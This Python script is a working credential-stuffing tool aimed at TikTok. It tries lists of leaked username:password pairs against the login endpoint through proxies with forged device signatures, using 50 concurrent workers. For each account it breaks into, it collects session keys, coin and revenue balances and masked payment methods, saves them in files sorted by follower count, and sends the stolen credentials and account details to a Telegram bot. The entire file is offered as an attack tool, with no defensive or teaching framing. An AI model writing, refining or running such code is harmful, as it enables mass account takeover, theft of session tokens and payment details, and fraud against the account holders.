import asyncio
import aiohttp
import json
import random
import os
import sys
import time
import re
from urllib.parse import urlencode
import SignerPy as L7N
import SignerPy
import dynosaur
import gnarly

language = "en"
proxy_url = "proxy"

admin_token = "token"
admin_id = id

os.makedirs("results", exist_ok=True)

baduesr = set()
try:
    with open("bad.txt", "r", encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if line:
                baduesr.add(line)
except FileNotFoundError:
    pass

try:
    with open("devices.json", "r") as f:
        devices = json.load(f)
except FileNotFoundError:
    print("devices.json not found!")
    exit()

def get_random_device():
    return random.choice(devices)

async def get_user_region(session, username):
    try:
        url = "https://user.tikmatrix.com/api/region"
        params = {'username': username}
        headers = {
            'User-Agent': "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36",
            'sec-ch-ua': '"Chromium";v="137", "Not/A)Brand";v="24"',
            'sec-ch-ua-mobile': "?1",
            'sec-ch-ua-platform': '"Android"',
            'Sec-Fetch-Site': "same-origin",
            'Sec-Fetch-Mode': "cors",
            'Sec-Fetch-Dest': "empty",
            'Referer': "https://user.tikmatrix.com/?username=Thomas",
            'Accept-Language': "tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7"
        }
        async with session.get(url, params=params, headers=headers, proxy=proxy_url, timeout=10) as resp:
            if resp.status == 200:
                data = await resp.json()
                country = data.get('region', {}).get('name', 'Unknown')
                flag = data.get('region', {}).get('flag', '🏳️')
                code = data.get('region', {}).get('code', 'N/A')
                return f"{country} ({code}) {flag}"
    except:
        pass
    return "Unknown"

async def get_level(session, user_id):
    url = "https://webcast16-normal-no1a.tiktokv.eu/webcast/user/"
    params = {
        "device_platform": "android",
        "ssmix": "a",
        "channel": "googleplay",
        "aid": "1233",
        "app_name": "musical_ly",
        "version_code": "360505",
        "version_name": "36.5.5",
        "manifest_version_code": "2023605050",
        "update_version_code": "2023605050",
        "ab_version": "36.5.5",
        "os_version": "10",
        "device_id": 0,
        "app_version": "30.1.2",
        "request_from": "profile_card_v2",
        "request_from_scene": "1",
        "scene": "1",
        "mix_mode": "1",
        "os_api": "34",
        "ac": "wifi",
        "request_tag_from": "h5",
        "target_uid": user_id,
        "device_type": "RMX3511",
        "webcast_sdk_version": "2920"
    }

    headers = {
        "User-Agent": (
            "com.zhiliaoapp.musically/2022703020 "
            "(Linux; U; Android 7.1.2; en; SM-N975F; "
            "Build/N2G48H;tt-ok/"
            + str(random.randint(1, 10**19))
            + ")"
        )
    }

    try:
        params.update(SignerPy.get(params=params))
        sign = SignerPy.sign(params=params)
        headers.update(sign)
    except:
        pass

    try:
        async with session.get(url, params=params, headers=headers, proxy=proxy_url, timeout=10) as resp:
            text = await resp.text()
            match = re.search(r'"default_pattern":"(.*?)"', text)
            if not match:
                return None
            value = match.group(1)
            return value.split("level")[0].split("Lv.")[1]
    except:
        return None

async def TikTok_Info(session, username):
    url = f"https://www.tiktok.com/@{username}"
    headers = {
        "User-Agent": (
            "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 "
            "Build/MRA58N) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/86.0.4240.198 "
            "Mobile Safari/537.36"
        )
    }
    try:
        async with session.get(url, headers=headers, proxy=proxy_url, timeout=10) as resp:
            if resp.status == 200:
                html = await resp.text()
                data = html.split('"userInfo":{"user":{', 1)[1].split("</sc", 1)[0]
                user_id = data.split('"id":"', 1)[1].split('"', 1)[0]
                following = data.split('"followingCount":', 1)[1].split(",", 1)[0]
                followers = data.split('"followerCount":', 1)[1].split(",", 1)[0]
                likes = data.split('"heart":', 1)[1].split(",", 1)[0]
                nickname = data.split('"nickname":"', 1)[1].split('"', 1)[0] if '"nickname":"' in data else ''
                signature = data.split('"signature":"', 1)[1].split('"', 1)[0] if '"signature":"' in data else ''
                verified = data.split('"verified":', 1)[1].split(",", 1)[0] if '"verified":' in data else 'false'
                private = data.split('"privateAccount":', 1)[1].split(",", 1)[0] if '"privateAccount":' in data else 'false'

                level = await get_level(session, user_id)
                region = await get_user_region(session, username)
                
                return {
                    "followers": followers,
                    "likes": likes,
                    "id": user_id,
                    "following": following,
                    "level": level if level else 1,
                    "nickname": nickname,
                    "bio": signature,
                    "verified": verified,
                    "private": private,
                    "region": region
                }
    except:
        pass
    return {"followers": 0, "likes": 0, "following": 0, "level": 1, "nickname": "", "bio": "", "verified": "false", "private": "false", "region": "Unknown (N/A) 🏳️"}

async def payment(session, sesions):
    cookies = {'sessionid': sesions}
    headers = {
        'accept': '*/*',
        'accept-language': 'ar,en;q=0.9,en-GB;q=0.8,en-US;q=0.7',
        'content-type': 'application/json',
        'origin': 'https://www.tiktok.com',
        'referer': 'https://www.tiktok.com/',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
    }
    json_data = {
        'configuration': {'environment': 'live', 'locale': 'ar', 'flow': 'web', 'color_theme': 'light'},
        'pms_params': {'amount_value': '0.31', 'currency': 'USD'},
        'country_or_region': 'IQ',
    }
    try:
        url = 'https://webcast.tiktok.com/webcast/wallet_api/fs/webapp_recharge_cashier/cashier_basic_info?aid=1988&os=windows'
        async with session.post(url, cookies=cookies, headers=headers, json=json_data, proxy=proxy_url, timeout=10) as resp:
            ST4 = await resp.json()
            zb_st4 = ST4.get("data", {}).get("methods", [])
            ks_st4 = [aa.get("masked_identity") for aa in zb_st4 if aa.get("masked_identity")]
            return ks_st4 if ks_st4 else False
    except:
        return False

async def coin_number(session, sessionid):
    coins, revenue = 0, 0
    try:
        cookies = {'sessionid': sessionid, 'tt-target-idc': 'alisg'}
        url = "https://webcast.tiktok.com/webcast/wallet_api/diamond_buy/permission/?aid=1988&device_platform=web_pc"
        headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
        async with session.get(url, headers=headers, cookies=cookies, proxy=proxy_url, timeout=10) as resp:
            if resp.status == 200:
                data = await resp.json()
                coins = data.get('data', {}).get('coins', 0)
                revenue = data.get('data', {}).get('exchange', {}).get('revenue', 0) / 100
    except:
        pass
    return {"coins": coins, "mony": revenue}

def save_secured_by_followers(username, password, followers):
    try:
        followers_count = int(followers)            
        if 0 <= followers_count <= 999:
            filename = "results/secured_0-999.txt"
        elif 1000 <= followers_count <= 1999:
            filename = "results/secured_1k-1.9k.txt"
        elif 2000 <= followers_count <= 2999:
            filename = "results/secured_2k-2.9k.txt"
        elif 3000 <= followers_count <= 3999:
            filename = "results/secured_3k-3.9k.txt"
        elif 4000 <= followers_count <= 4999:
            filename = "results/secured_4k-4.9k.txt"
        elif 5000 <= followers_count <= 5999:
            filename = "results/secured_5k-5.9k.txt"
        elif 6000 <= followers_count <= 6999:
            filename = "results/secured_6k-6.9k.txt"
        elif 7000 <= followers_count <= 7999:
            filename = "results/secured_7k-7.9k.txt"
        elif 8000 <= followers_count <= 8999:
            filename = "results/secured_8k-8.9k.txt"
        elif 9000 <= followers_count <= 9999:
            filename = "results/secured_9k-9.9k.txt"
        elif 10000 <= followers_count <= 99999:
            filename = "results/secured_10k-99k.txt"
        elif followers_count > 99999:
            filename = "results/secured_100k+.txt"
        else:
            filename = "results/secured_unknown.txt"            
        with open(filename, 'a', encoding='utf-8') as f:
            f.write(f'{username}:{password}\n')                
    except:
        with open('results/secured.txt', 'a', encoding='utf-8') as f:
            f.write(f'{username}:{password}\n')

class TikTokChecker:
    def __init__(self):
        self.start_time = time.time()
        self.checked = 0
        self.hits = 0
        self.bad = 0
        self.tofa = 0
        self.secured = 0
        self.coinss = 0
        self.monyy = 0.0
        self.retry = 0
        self.cpm = 0
        self.verified = 0
        self.twofa = 0
        
        self.hits_0_1k = 0
        self.hits_1k_10k = 0
        self.hits_10k_100k = 0
        self.hits_100k_1m = 0
        self.hits_1m_plus = 0
        
        self.secure_0_1k = 0
        self.secure_1k_10k = 0
        self.secure_10k_100k = 0
        self.secure_100k_1m = 0
        self.secure_1m_plus = 0
        
        self.users_2l = 0
        self.users_3l = 0
        self.users_4l = 0
        self.users_5l = 0
        
        self.lines = 0
        self.checked_all = 0

    def pp(self):
        stats = f"""\033[36mHits:\033[32m{self.hits}\033[0m | \033[36mBads:\033[31m{self.bad}\033[0m | \033[36mSecure:\033[33m{self.secured}\033[0m | \033[36mCPM:\033[37m{self.cpm}\033[0m | \033[36mRetry:\033[37m{self.retry}\033[0m

\033[33m[ HITS INFO ]\033[0m
\033[36m0-1K\033[0m    : \033[32m{self.hits_0_1k}\033[0m
\033[36m1K-10K\033[0m   : \033[32m{self.hits_1k_10k}\033[0m
\033[36m10K-100K\033[0m : \033[32m{self.hits_10k_100k}\033[0m
\033[36m100K-1M\033[0m  : \033[32m{self.hits_100k_1m}\033[0m
\033[36m+1M\033[0m    : \033[32m{self.hits_1m_plus}\033[0m

\033[33m[ SECURE INFO ]\033[0m
\033[36m0-1K\033[0m    : \033[33m{self.secure_0_1k}\033[0m
\033[36m1K-10K\033[0m   : \033[33m{self.secure_1k_10k}\033[0m
\033[36m10K-100K\033[0m : \033[33m{self.secure_10k_100k}\033[0m
\033[36m100K-1M\033[0m  : \033[33m{self.secure_100k_1m}\033[0m
\033[36m+1M\033[0m    : \033[33m{self.secure_1m_plus}\033[0m

\033[33m[ USERS INFORMATION ]\033[0m
\033[36m2L Users\033[0m : \033[37m{self.users_2l}\033[0m | \033[36m3L Users\033[0m : \033[37m{self.users_3l}\033[0m | \033[36m4L Users\033[0m : \033[37m{self.users_4l}\033[0m | \033[36m5L Users\033[0m : \033[37m{self.users_5l}\033[0m

\033[33mMoney:\033[32m{self.monyy:.2f}\033[0m | \033[33mCoin:\033[32m{self.coinss}\033[0m | \033[33mVerified:\033[37m{self.verified}\033[0m | \033[33m2FA:\033[37m{self.twofa}\033[0m | \033[33mChecked:\033[37m{self.checked}/{self.lines}\033[0m"""
        sys.stdout.write('\033[H\033[J')
        sys.stdout.write(stats)
        sys.stdout.flush()

    async def ppp(self):
        while True:
            self.pp()
            await asyncio.sleep(0.3)

    def update_hits_followers(self, followers):
        try:
            f = int(followers)
            if 0 <= f <= 999:
                self.hits_0_1k += 1
            elif 1000 <= f <= 9999:
                self.hits_1k_10k += 1
            elif 10000 <= f <= 99999:
                self.hits_10k_100k += 1
            elif 100000 <= f <= 999999:
                self.hits_100k_1m += 1
            elif f >= 1000000:
                self.hits_1m_plus += 1
        except:
            pass

    def update_secure_followers(self, followers):
        try:
            f = int(followers)
            if 0 <= f <= 999:
                self.secure_0_1k += 1
            elif 1000 <= f <= 9999:
                self.secure_1k_10k += 1
            elif 10000 <= f <= 99999:
                self.secure_10k_100k += 1
            elif 100000 <= f <= 999999:
                self.secure_100k_1m += 1
            elif f >= 1000000:
                self.secure_1m_plus += 1
        except:
            pass

    def update_user_level(self, level):
        try:
            l = int(level)
            if 0 <= l <= 9:
                self.users_2l += 1
            elif 10 <= l <= 19:
                self.users_3l += 1
            elif 20 <= l <= 29:
                self.users_4l += 1
            elif l >= 30:
                self.users_5l += 1
        except:
            pass

    async def send_discord_webhook(self, session, username, password, hh, ses):
        try:
            user_info = await TikTok_Info(session, username)
            followers = user_info.get('followers', 0)      
            level = user_info.get('level', 1)
            nickname = user_info.get('nickname', '')
            bio = user_info.get('bio', '')
            verified = user_info.get('verified', 'false')
            private = user_info.get('private', 'false')
            region = user_info.get('region', 'Unknown (N/A) 🏳️')
            
            if hh == 1:
                self.update_hits_followers(followers)
                self.update_user_level(level)
                mons = await coin_number(session, ses)
                card = await payment(session, ses)
                self.coinss += int(mons['coins'])
                self.monyy += float(mons['mony'])
                ass = f'''Hit | {username}:{password} - | name= {nickname} | bio= {bio} | verified= {verified} | private= {private} | followers= {followers} | following= {user_info.get('following', 0)} | likes= {user_info.get('likes', 0)} | level= {level} | coins= {mons['coins']} | money= {mons['mony']} | payment= {card} | sessionid= {ses} | region= {region}'''
                with open('results/hits.txt', 'a', encoding='utf-8') as f:
                    f.write(f'{username}:{password}:{ses}\n')
                with open('results/hits_info.txt', 'a', encoding='utf-8') as f:
                    f.write(f'{ass}\n')
            elif hh == 2:
                self.update_secure_followers(followers)
                self.update_user_level(level)
                ass = f'''Secure | {username}:{password} - | name= {nickname} | bio= {bio} | verified= {verified} | private= {private} | followers= {followers} | following= {user_info.get('following', 0)} | likes= {user_info.get('likes', 0)} | level= {level} | region= {region}'''
                save_secured_by_followers(username, password, followers)
                with open('results/secured_info.txt', 'a', encoding='utf-8') as f:
                    f.write(f'{ass}\n')
            elif hh == 3:
                self.update_user_level(level)
                self.twofa += 1
                ass = f'''2FA | {username}:{password} - | name= {nickname} | bio= {bio} | verified= {verified} | private= {private} | followers= {followers} | following= {user_info.get('following', 0)} | likes= {user_info.get('likes', 0)} | level= {level} | region= {region}'''
                with open('results/2fa.txt', 'a', encoding='utf-8') as f:
                    f.write(f'{username}:{password}\n')
                with open('results/2fa_info.txt', 'a', encoding='utf-8') as f:
                    f.write(f'{ass}\n')
            
            payload = {"chat_id": admin_id, "text": ass}    
            async with session.post(f"https://api.telegram.org/bot{admin_token}/sendMessage", json=payload, proxy=proxy_url, timeout=10) as resp:
                pass
        except:
            pass

    async def attempt_login(self, session, user, pwd):
        try:
            if user in baduesr:
                return None, "bad"
            
            device = get_random_device()
            user_agent = device["user_agent"]
            did = device["device_id"]
            msToken = device["msToken"]
            verifyFp = device["verifyFp"]
            csrf_token = device["tt_csrf_token"]
            ttwid = device["ttwid"]
            tt_chain_token = device["tt_chain_token"]

            body_data = {
                "mix_mode": "1",
                "username": L7N.xor(user),
                "password": L7N.xor(pwd),
                "aid": "1459",
                "is_sso": "false",
                "account_sdk_source": "web",
                "region": "US",
                "language": language,
                "locale": language,
                "did": did,
                "fixed_mix_mode": "1"
            }
            body = urlencode(body_data)

            shark = {
                "aid": 1459, 
                "app_name": "Tik_Tok_Login", 
                "channel": "tiktok_web",
                "device_platform": "web_pc", 
                "device_id": did, 
                "region": "US",
                "priority_region": "", 
                "os": "windows", 
                "root_referer": "https://www.google.com/",
                "cookie_enabled": True, 
                "screen_width": 1920, 
                "screen_height": 1080,
                "browser_language": "en", 
                "browser_platform": "Win32",
                "browser_name": "Mozilla", 
                "browser_version": user_agent,
                "browser_online": True, 
                "verifyFp": verifyFp,
                "app_language": "en", 
                "webcast_language": "en",
                "is_page_visible": True, 
                "focus_state": True,
                "is_fullscreen": False, 
                "history_len": 10,
                "user_is_login": False, 
                "data_collection_enabled": False
            }
            shark_extra = json.dumps(shark, separators=(',', ':'))

            params = {
                "multi_login": "1", 
                "did": did, 
                "locale": language,
                "app_language": "en", 
                "aid": "1459",
                "account_sdk_source": "web", 
                "sdk_version": "2.1.13-tiktok",
                "language": language, 
                "verifyFp": verifyFp,
                "target_aid": "", 
                "standalone_aid": "",
                "shark_extra": shark_extra,
                "msToken": msToken,
                "X-Bogus": "1"
            }
            
            xgny = gnarly.encrypt(qs="", body=body, ua=user_agent)
            xdon = dynosaur.encrypt(qs="", body=body, ua=user_agent)
            params.update({"X-Dynosaur": xdon, "X-Gnarly": xgny})
            
            headers = {
                "accept": "application/json, text/javascript",
                "accept-language": "en,en-US;q=0.9,en;q=0.8",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://www.tiktok.com",
                "referer": "https://www.tiktok.com/",
                "user-agent": user_agent,
                "x-tt-passport-csrf-token": csrf_token,
                "x-tt-passport-ttwid-ticket": ttwid,
                "X-Dynosaur": xdon, 
                "X-Gnarly": xgny
            }

            cookies = {
                'passport_csrf_token': csrf_token,
                'passport_csrf_token_default': csrf_token,
                'tt_chain_token': tt_chain_token,
                'tt_csrf_token': csrf_token,
                'ttwid': ttwid,
                'msToken': msToken,
            }
            
            sog = {
                "X-Dynosaur": xdon,
                "msToken": msToken,
                "X-Bogus": "1",
                "X-Gnarly": xgny,
            }
            signed_url = f'https://login-no1a.www.tiktok.com/passport/web/user/login/?{urlencode(sog)}'
            
            async with session.post(url=signed_url, params=params, headers=headers, cookies=cookies, data=body, proxy=proxy_url, timeout=15) as resp:
                json_resp = await resp.json()
                response_str = str(json_resp)
                
                if 'session_key' in response_str:
                    session_key = json_resp.get('data', {}).get('session_key', '')
                    with open("session.txt", "a") as z:
                        z.write(f"{session_key}\n")
                    return session_key, "hit"
                
                elif 'verify_ticket' in response_str or 'passport_ticket' in response_str:
                    if '2-step verification' in response_str or '2step' in response_str.lower():
                        return None, "2fa"
                    return None, "secured"
                    
                elif '2-step verification' in response_str:
                    return None, "2fa"
                
                elif "doesn't match" in response_str or "Incorrect" in response_str or "doesn't exist" in response_str:
                    with open("bad.txt", "a") as z:
                        z.write(f"{user}\n")
                    return None, "bad"
                
                else:
                    return None, "bad"

        except:
            return None, "bad"

    async def worker(self, queue):
        async with aiohttp.ClientSession() as session:
            while True:
                task = await queue.get()
                if task is None:
                    queue.task_done()
                    break
                user, pwd = task
                session_key, status = await self.attempt_login(session, user.strip(), pwd.strip())
                self.checked += 1
                if status == "hit":
                    self.hits += 1
                    await self.send_discord_webhook(session, user, pwd, 1, session_key)
                elif status == "bad":
                    self.bad += 1
                elif status == "2fa":
                    self.tofa += 1
                    await self.send_discord_webhook(session, user, pwd, 3, None)
                elif status == "secured":
                    self.secured += 1
                    await self.send_discord_webhook(session, user, pwd, 2, None)
                queue.task_done()

    async def run(self):
        try:
            with open("accounts.txt", "r", encoding="utf-8") as f:
                accounts = [line.strip() for line in f if ":" in line]
        except FileNotFoundError:
            print("accounts.txt not found")
            return

        self.lines = len(accounts)
        queue = asyncio.Queue()

        for acc in accounts:
            username, password = acc.split(":", 1)
            await queue.put((username, password))

        asyncio.create_task(self.ppp())

        CONCURRENCY = 50
        workers = [asyncio.create_task(self.worker(queue)) for _ in range(CONCURRENCY)]

        await queue.join()

        for _ in workers:
            await queue.put(None)

        await asyncio.gather(*workers, return_exceptions=True)
        

if __name__ == '__main__':
    checker = TikTokChecker()
    asyncio.run(checker.run())